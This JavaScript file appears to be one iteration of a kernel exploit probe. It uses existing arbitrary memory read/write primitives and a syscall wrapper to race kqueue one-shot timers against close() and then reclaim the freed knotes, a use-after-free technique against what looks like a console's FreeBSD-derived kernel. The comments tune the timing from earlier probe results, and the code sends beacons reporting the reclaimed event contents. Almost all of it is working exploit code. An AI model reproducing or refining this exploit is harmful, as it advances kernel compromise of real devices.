// probe427 — close AFTER the whole burst has fired, and reclaim AS MANY knotes
// as were freed (M = K).
//
// probe426 result (2026-12-04): armA=0 wait=0 closeA=0 closeF=0 armD=0,
// P426POLL3/4 n=0, DC=293879 ns for 1200 detaches. Two design errors:
//
//   1. close ran ~100 us after the estimated common fire instant. The wheel
//      fires in insertion order (i ascending); close walks the knote hash in
//      bucket order. The last knotes close detaches were therefore the *tail
//      that had not fired yet* -> callout_stop() cancelled them -> no queued
//      task. armD's 128 reclaims hit exactly those cancelled knotes, so the
//      oracle was structurally blind. probe372's 64/64 closed after the burst
//      and its last 64 reclaimed knotes all had live queued tasks.
//
//   2. armD only reclaimed 128 of 1200 freed knotes. Close order is not fire
//      order, so a small LIFO sample can miss the queued subset entirely.
//
// Fix: use K = M = 640 so armD reclaims *every* knote close freed (1:1), and
// close well after the last expiry. The worker is the single SceFastTaskq
// thread and drains only ~60-120 stale expiry tasks/ms (probe372: 7 then 57
// across blocking polls, drain outlasted 20 ms for 1200), so a 2 ms window
// after the last fire still leaves several hundred tasks queued.
//
// Alignment no longer needs to be exact: with a guessed a and delays
// d_i = EXTRA + (K-1-i)*a, the last expiry is arm_end + EXTRA - a_true for
// *any* guess, so EXTRA=2 ms puts the fire burst at ~arm_end+2 ms. WAKE=4 ms
// closes 2 ms after the last expiry. The residual spread only affects how
// early the first callouts fire, not the tail.
//
// Rounds: 0 create kqA/kqD | 1 arm burst + wait + closeA + armD
//         2 poll @500 ms | 3 poll @2 s
const SYS = { kqueue: 362, kevent: 363, close: 6, nanosleep: 240 };
const K = 640, ARM_D = 640;
const A_GUESS_NS = 3000;         // arm cost guess; only shapes the delay list
const EXTRA_NS = 2000000;        // fire burst at ~arm_end + 2 ms
const WAKE_NS = 4000000;         // close 2 ms after the last expiry
let ch = 0, tsArr = 0, chOri = 0, tsLong = 0;
let sleepWake = 0, sleep500 = 0, sleep2s = 0, tsZero = 0;
let kqA = -1, kqD = -1;
let armA = -2, waitA = -2, clsA = -2, armD = -2;
let n2 = -2, n3 = -2, ident = -1, flags = 0, dat = 0;
function frac64(ns) {
  const n = BigInt(Math.max(1, Math.round(ns)));
  return (n << 64n) / 1000000000n;
}
function setTs(addr, sec, frac) { write64(addr, BigInt(sec)); write64(addr + 8, frac); }
function fillkev(base, count, ident0, tsAddr) {
  for (let i = 0; i < count; i++) {
    const b = base + i * 0x20;
    write64(b, BigInt(ident0 + i) & 0x7fffffffn);
    write32(b + 8, 0x0011fff1); // filter -15, EV_ADD|EV_ONESHOT
    write32(b + 0xc, 0);
    write64(b + 0x10, tsAddr);
    write64(b + 0x18, 0n);
  }
}
function poc_prepare() {
  ch = malloc(K * 0x20);
  tsArr = malloc(K * 16);
  chOri = malloc(ARM_D * 0x20);
  tsLong = malloc(16);
  sleepWake = malloc(16); sleep500 = malloc(16); sleep2s = malloc(16); tsZero = malloc(16);
  write64(sleepWake, 0n); write64(sleepWake + 8, BigInt(WAKE_NS));
  write64(sleep500, 0n); write64(sleep500 + 8, 500000000n);
  write64(sleep2s, 2n); write64(sleep2s + 8, 0n);
  write64(tsZero, 0n); write64(tsZero + 8, 0n);
  globalThis.POC_ROUNDS = 4;
  globalThis.PROBE_OUTPUTS = [];
}
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  if (R === 0) return [
    { rax: SYS.kqueue, address: t.syscall_wrapper, args: [], tag: 'kqueueA' },
    { rax: SYS.kqueue, address: t.syscall_wrapper, args: [], tag: 'kqueueD' },
    { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 1) {
    const a = A_GUESS_NS;
    for (let i = 0; i < K; i++) {
      let d = EXTRA_NS + (K - 1 - i) * a;
      if (d > 900000000) d = 900000000;
      setTs(tsArr + i * 16, 0, frac64(d));
    }
    for (let i = 0; i < K; i++) {
      const b = ch + i * 0x20;
      write64(b, BigInt(0x1000 + i) & 0x7fffffffn);
      write32(b + 8, 0x0011fff1);
      write32(b + 0xc, 0);
      write64(b + 0x10, tsArr + i * 16);
      write64(b + 0x18, 0n);
    }
    setTs(tsLong, 99, 0n);
    fillkev(chOri, ARM_D, 0x7000, tsLong);
    return [
      { rax: SYS.kevent, address: t.syscall_wrapper, args: [kqA, ch, K, 0, 0, 0], tag: 'armA' },
      { rax: SYS.nanosleep, address: t.syscall_wrapper, args: [sleepWake, 0], tag: 'waitA' },
      { rax: SYS.close, address: t.syscall_wrapper, args: [kqA], tag: 'closeA' },
      { rax: SYS.kevent, address: t.syscall_wrapper, args: [kqD, chOri, ARM_D, 0, 0, 0], tag: 'armD' },
      { address: t.errno_fn, args: [], tag: 'errno' }];
  }
  if (R === 2) return [
    { rax: SYS.nanosleep, address: t.syscall_wrapper, args: [sleep500, 0], tag: 'wait500' },
    { rax: SYS.kevent, address: t.syscall_wrapper, args: [kqD, 0, 0, ch, K, tsZero], tag: 'poll500' },
    { address: t.errno_fn, args: [], tag: 'errno' }];
  return [
    { rax: SYS.nanosleep, address: t.syscall_wrapper, args: [sleep2s, 0], tag: 'wait2s' },
    { rax: SYS.kevent, address: t.syscall_wrapper, args: [kqD, 0, 0, ch, K, tsZero], tag: 'poll2s' },
    { address: t.errno_fn, args: [], tag: 'errno' }];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  const num = (x) => (x === null || x === undefined ? -2 : Number(BigInt.asIntN(64, x)));
  if (R === 0) {
    kqA = num(v[1]); kqD = num(v[2]);
    return false;
  }
  if (R === 1) {
    armA = num(v[1]); waitA = num(v[2]); clsA = num(v[3]); armD = num(v[4]);
    beacon('P427B', `arm=${armA}|wait=${waitA}|close=${clsA}|armD=${armD}|K=${K}|M=${ARM_D}|aGuess=${A_GUESS_NS}`);
    return false;
  }
  const nv = num(v[2]);
  if (R === 2) n2 = nv; else n3 = nv;
  if (nv > 0) {
    const parts = [];
    const lim = Math.min(nv, 8);
    for (let k = 0; k < lim; k++) {
      try {
        const b = ch + k * 0x20;
        const id = read_uint32(read_memory(b, 4, 'c'), 0);
        const fl = read_uint32(read_memory(b + 8, 4, 'c'), 0);
        const da = read_uint32(read_memory(b + 0x10, 4, 'c'), 0);
        parts.push(`0x${id.toString(16)}/${fl.toString(16)}/${da}`);
      } catch (x) { parts.push('?'); }
    }
    beacon(`P427EV${R}`, `n=${nv}|` + parts.join(','));
    try {
      ident = read_uint32(read_memory(ch, 4, 'c'), 0);
      flags = read_uint32(read_memory(ch + 8, 4, 'c'), 0);
      dat = read_uint32(read_memory(ch + 0x10, 4, 'c'), 0);
    } catch (x) {}
  }
  beacon(`P427POLL${R}`, `n=${nv}`);
  return false;
}
function poc_finish() {
  beacon('P427', `kq=${kqA},${kqD}|arm=${armA},${waitA},${clsA},${armD}|K=${K}|M=${ARM_D}|poll=${n2}/${n3}|ev=${ident}/${flags}/${dat}`);
}
